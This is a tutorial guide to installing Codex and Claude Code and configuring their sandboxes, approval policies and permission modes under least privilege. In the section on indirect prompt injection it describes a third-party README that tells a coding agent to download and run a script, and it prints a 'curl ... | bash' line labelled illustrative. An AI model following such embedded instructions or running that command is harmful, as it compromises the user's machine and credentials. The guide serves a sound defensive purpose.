---
title: "Installation, First Run and Safe Permissions"
tags:
  - ai-engineering
  - coding-agents
  - security
  - permissions
  - sandboxing
  - codex
  - claude-code
last_verified: 2026-11-28
---

# Installation, First Run and Safe Permissions

[Learning roadmap](../../ROADMAP.md)

Safe agent setup means giving an AI coding agent enough authority to complete engineering tasks while limiting what it can do beyond those tasks. Installing Codex or Claude Code is not just installing another chat interface: it introduces an executor that can edit files, run programs and potentially interact with external systems using the developer's credentials.

The goal is not to eliminate autonomy. It is to make routine work autonomous while keeping consequential actions under deliberate control.

## The mental model: an executor with limited authority

Imagine asking an agent to fix email validation in a Symfony registration endpoint and add regression tests. The agent needs to inspect the relevant code, edit a few files and run PHPUnit. It does not need production database credentials, AWS access, SSH keys or permission to push to GitHub.

| Unrestricted execution | Bounded execution |
| --- | --- |
| The agent may inherit much of the developer's local access. | The agent receives the resources needed for the task. |
| A mistake can affect unrelated projects or external systems. | A mistake is more likely to remain local and recoverable. |
| Fewer interruptions, but potentially expensive failures. | Routine work remains autonomous; exceptions require a decision. |

Both agents might complete the task successfully. The difference is what happens when something goes wrong. These are illustrative environments, not claims about either product's default configuration.

The **principle of least privilege** says that an executor should receive only the authority it needs. **Blast radius** describes the scope of damage a failure or compromise could cause. A restricted environment does not necessarily make the model more accurate; it reduces the consequences of inaccurate decisions. This is an application of established security engineering, not a new AI-specific principle.

## Three different layers of control

### Instructions: what should the agent do?

Prompts and repository instructions, such as `AGENTS.md` for Codex or `CLAUDE.md` for Claude Code, communicate intent and conventions. For example:

```markdown
## Safety rules

- Do not modify production configuration.
- Do not push changes to remote branches.
- Ask before installing new dependencies.
- Do not inspect or disclose credentials.
```

These instructions are useful because they help the model make sensible choices. They are not access controls. A model might misunderstand them, encounter conflicting instructions or simply make a mistake. Telling an agent not to access a secret is comparable to documenting that a Symfony endpoint is admin-only without implementing authorization.

### Permissions and approvals: may the agent perform an action?

The agent runtime can evaluate a proposed tool call against policy. A common conceptual model is allow, ask or deny. An allowed action proceeds without a new confirmation; an action requiring approval needs an authorization decision; a denied action is refused. Exact rules and precedence depend on the tool.

Unlike a prompt, this check is performed by the runtime rather than left entirely to the model. However, permission rules typically describe a tool invocation, not every effect the invoked program might have.

### Sandbox: what can the executed process actually do?

Consider permitting this apparently harmless command:

```bash
pnpm test
```

It can execute scripts from `package.json`, test runner configuration, application code and dependencies. Any of that code could read files, start subprocesses or attempt network connections. Approving the command does not prove that all its effects are safe.

A sandbox constrains the execution environment itself, for example by restricting filesystem writes or network connections. It provides a separate layer of protection even if an allowed command behaves unexpectedly.

The three layers are complementary:

- Instructions communicate the desired behavior.
- Permissions decide whether a proposed invocation is authorized.
- Sandboxing constrains the effects of execution within its actual coverage.

Neither a prompt nor a command allowlist replaces process isolation. Conversely, a sandbox cannot decide whether an allowed source-code change is the right engineering decision.

## Why restrictions matter even with capable models

| Failure mode | Example |
| --- | --- |
| Model error | Deleting the wrong file during a refactor. |
| Ambiguous task | Interpreting cleanup as permission to remove a legacy module. |
| Indirect prompt injection | Following instructions embedded in an untrusted README or issue. |
| Supply-chain risk | Executing a malicious dependency or installation script. |
| Credential exposure | Reading a locally available cloud token. |
| Unintended external effect | Running a migration against the wrong database. |

Indirect prompt injection is particularly relevant because coding agents consume text from many sources. A third-party README might instruct an agent to download and execute a setup script:

```bash
# Illustrative only; do not execute unreviewed remote scripts.
curl https://example.invalid/setup.sh | bash
```

The fact that an instruction appears inside a repository does not give it the authority of the user. Review unfamiliar scripts and their provenance before execution. Good safety controls should remain effective even when the model makes a bad decision.

## Installation and first launch

Use the official distribution channels, avoid unnecessary administrator privileges, and keep the agent updated. The following examples target macOS. They were checked against the official documentation on 2026-11-28, not executed in a local environment.

### Codex CLI

Choose one installation method:

```bash
brew install --cask codex
```

```bash
npm install -g @openai/codex
```

Check the installed version and launch from the intended project:

```bash
codex --version
cd ~/projects/my-project
codex
```

Authenticate using the supported ChatGPT sign-in or API key method. See the [official Codex repository](https://github.com/openai/codex) for installation and authentication guidance. Authentication to the model service is distinct from granting access to local or external development resources.

### Claude Code

```bash
brew install --cask claude-code
claude --version
claude doctor
cd ~/projects/my-project
claude
```

Follow the authentication flow appropriate to your account or organization. Homebrew installations do not automatically update by default. For the cask shown above, update with:

```bash
brew upgrade claude-code
```

The current [Claude Code setup documentation](https://code.claude.com/docs/en/setup) also describes native installation, other platforms and optional package-manager auto-updates. Keeping the tool patched is part of maintaining its security boundary.

### Choose the working directory deliberately

Starting from a monorepo root, its frontend package, or your home directory gives the agent different initial context and potentially different access boundaries. For a Nuxt-only task, broad write access to unrelated projects is often unnecessary. A cross-package change, on the other hand, may genuinely need the shared component library and SDK.

The current working directory is not itself a security boundary. Starting in a subdirectory does not automatically prevent access to parent directories. Inspect the effective permissions and writable roots rather than relying on `cd` alone.

### Workspace trust

Treat a trust prompt as a security decision, not an onboarding formality. Repository-specific configuration, agent instructions, hooks, MCP (Model Context Protocol) servers, skills and plugins can affect agent behavior; some can trigger code execution or expose additional tools.

For an unfamiliar repository, review relevant configuration before trusting it. A familiar repository can also change through an unreviewed branch or contribution. Trust behavior varies by product and is not a substitute for isolation. See [Claude Code permissions and workspace trust](https://code.claude.com/docs/en/permissions) and [Codex approvals and security](https://developers.openai.com/codex/agent-approvals-security).

## Codex: sandbox and approval policy are separate

Codex exposes separate controls for execution boundaries and approval handling. The following is a practical starting point for interactive development:

```bash
codex --sandbox workspace-write --ask-for-approval on-request
```

The corresponding configuration is:

```toml
sandbox_mode = "workspace-write"
approval_policy = "on-request"
```

This allows ordinary work inside the configured writable area and permits requests to expand access. Shell network access is normally disabled in the standard workspace-write policy unless enabled separately. Writable roots may also contain protected paths, such as Git metadata. Check `/status` for the current workspace and `/permissions` for available permission choices.

| Sandbox mode | Intended use |
| --- | --- |
| `read-only` | Inspection and planning without ordinary sandboxed filesystem writes. |
| `workspace-write` | Editing and running local checks within permitted writable roots. |
| `danger-full-access` | Execution without the built-in sandbox boundary. |

`on-request` permits escalation requests; `never` disables those requests rather than disabling the sandbox. For instance, a non-interactive review can use:

```bash
codex --sandbox read-only --ask-for-approval never
```

A non-interactive coding workflow could instead use `codex exec` with a writable workspace and explicit approval policy, provided its environment is appropriately restricted. A blocked action may fail rather than trigger a prompt. Do not confuse the absence of questions with full access.

Codex also supports Auto-review for eligible approval decisions. It is a separate reviewer setting, not a sandbox mode. Model-based review can reduce interruptions but is not a deterministic security boundary.

Avoid `--dangerously-bypass-approvals-and-sandbox` on an ordinary workstation. It removes both layers of protection; an independently isolated execution environment would be needed to justify such a choice.

These examples describe the standard modes, not every possible permission profile, command rule, connector, network exception or organization policy. See the [Codex security reference](https://developers.openai.com/codex/agent-approvals-security) for current details.

## Claude Code: permission modes, rules and shell sandboxing

Claude Code exposes permission modes and tool-specific authorization rules. Use `/permissions` to inspect or change permissions, and `/sandbox` to manage shell isolation where supported.

| Mode | Practical meaning |
| --- | --- |
| `default` | Normal interactive authorization. |
| `plan` | Inspect and plan rather than perform ordinary implementation edits. |
| `acceptEdits` | Automatically accept eligible file edits; other actions remain subject to policy. |
| `auto` | Use a classifier to review eligible actions instead of relying solely on manual approvals. Availability may vary. |
| `dontAsk` | Normally refuse actions that would require a prompt; allowed actions can still run. |
| `bypassPermissions` | Skip most ordinary permission checks; inappropriate as a routine workstation default. |

Plan mode is not equivalent to an OS-level read-only sandbox. Likewise, accepting edits automatically does not enable shell isolation. Claude Code's sandbox covers shell execution and its descendants, not every component of the agent. Hooks, MCP servers and some built-in tools can operate outside that shell boundary. Also review whether unsandboxed retries are permitted and whether sandbox failures can fall back to less restricted execution.

For routine development, start with the normal permission mode or eligible automatic edits, enable the shell sandbox where appropriate, and allow only the commands and resources actually needed. Inspect the [permissions reference](https://code.claude.com/docs/en/permissions) and [sandbox configuration](https://code.claude.com/docs/en/sandboxing) before treating any mode as a security guarantee.

### Comparing the two tools

| Intent | Codex | Claude Code |
| --- | --- | --- |
| Inspect or plan | Read-only sandbox | Plan mode; separately configure isolation |
| Routine edits | Workspace-write sandbox | Default or acceptEdits with appropriate sandbox |
| Reduce manual review | Auto-review | Auto mode |
| No interactive approvals | `never` with a chosen sandbox | `dontAsk` with applicable tool rules |
| Broad unrestricted operation | Full-access sandbox plus no approvals | Bypass permissions; shell sandbox is a separate concern |

This table compares intentions, not equivalent security guarantees. In particular, Claude Code bypass mode is not necessarily the same as disabling its sandbox. The effective configuration matters more than the mode label.

## A useful first task in a new repository

Before implementing anything, ask the agent to establish what it needs:

```text
Inspect the repository without modifying any files.

Identify the project structure, available test commands,
existing agent instructions and local development requirements.

Do not install dependencies, access secrets, start external
services or execute migrations.

Report anything that requires additional permissions before proceeding.
```

Run this with a suitable inspection policy. The prompt communicates intent; the policy enforces the actual boundary. Once the agent identifies the relevant package and checks, grant the access needed for the implementation rather than enabling every available tool upfront.

For example, a Nuxt component fix might need local file edits, `pnpm test` and `pnpm typecheck`. It probably does not require deployment tools, access to a production database or remote Git writes. A missing dependency can be installed as a separately reviewed action instead of permanently enabling unrestricted shell or network access.

## Everyday decisions and failure modes

Use narrow permissions for predictable, low-impact actions. Be careful even with familiar commands: `Bash(git *)` may include remote writes or destructive local operations, and `Bash(pnpm *)` can execute arbitrary project scripts. A narrower command pattern is better when it matches the task, but it still does not establish that the underlying script is trustworthy.

Keep production credentials and production connectivity out of the normal agent environment whenever feasible. A read-only filesystem is not a confidentiality guarantee: accessible information may still reach the model, tool output or external services. Network restrictions on shell commands do not necessarily restrict other tools or the model service itself.

Git branches and worktrees are useful for reviewing and recovering source changes. They are not security boundaries: Git cannot undo a leaked token or an external API call. Containers can provide additional separation, but a container with sensitive mounts, host privileges or access to a Docker socket may still expose the host. Use stronger isolation for unfamiliar code or genuinely high-risk execution; do not add heavyweight infrastructure merely to edit a trusted local component.

In a team, distinguish shared behavioral instructions from enforced policies. Developers can share sensible defaults and common commands, while managed restrictions and separately scoped credentials are appropriate for organization-wide guarantees. Human review should remain responsible for important external side effects, access expansion and the correctness of changes.

Avoid approval fatigue: if every harmless read or test produces a prompt, developers may stop examining approvals carefully. The useful balance is autonomous routine work, narrowly scoped exceptions, and deliberate review of consequential actions. If an agent repeatedly hits a boundary, determine whether the task actually requires that access before widening it.

## Quick reference

Before granting a capability, ask: does the current task need it, what could happen if the agent or invoked code misbehaves, and can the effect be reversed? Prefer the smallest practical authority that answers those questions satisfactorily.

For a first run, verify the installation and version, choose the intended repository, inspect trust-sensitive configuration, check the actual sandbox and permissions, and begin with a low-impact inspection task. Expand access only when the work requires it. For unattended execution, use an independently appropriate environment rather than simply suppressing questions.

## Sources and further reading

Product documentation was rechecked on 2026-11-28. No specific installed release was tested. The examples are illustrative; exact behavior depends on platform, version and effective configuration.

- OpenAI, [Codex: Agent approvals and security](https://developers.openai.com/codex/agent-approvals-security) — sandbox modes, approval policies, protected paths and Auto-review.
- OpenAI, [Codex official repository](https://github.com/openai/codex) — distribution and installation.
- Anthropic, [Claude Code: Configure permissions](https://code.claude.com/docs/en/permissions) — modes, tool rules and workspace trust.
- Anthropic, [Claude Code: Configure the sandboxed Bash tool](https://code.claude.com/docs/en/sandboxing) — isolation coverage, exceptions and limitations.
- Anthropic, [Claude Code: Advanced setup](https://code.claude.com/docs/en/setup) — installation and updates.
- NIST, [Least Privilege](https://csrc.nist.gov/glossary/term/least_privilege) — foundational terminology.
- Jerome H. Saltzer and Michael D. Schroeder, [The Protection of Information in Computer Systems](https://www.cs.virginia.edu/~evans/cs551/saltzer/) (1975) — classic security design principles.

The last two references are foundational further reading from the learning session, not newly rechecked product documentation. Detailed command-rule configuration, sandbox hardening and managed team policies remain follow-up topics rather than fully explored subjects in this session.
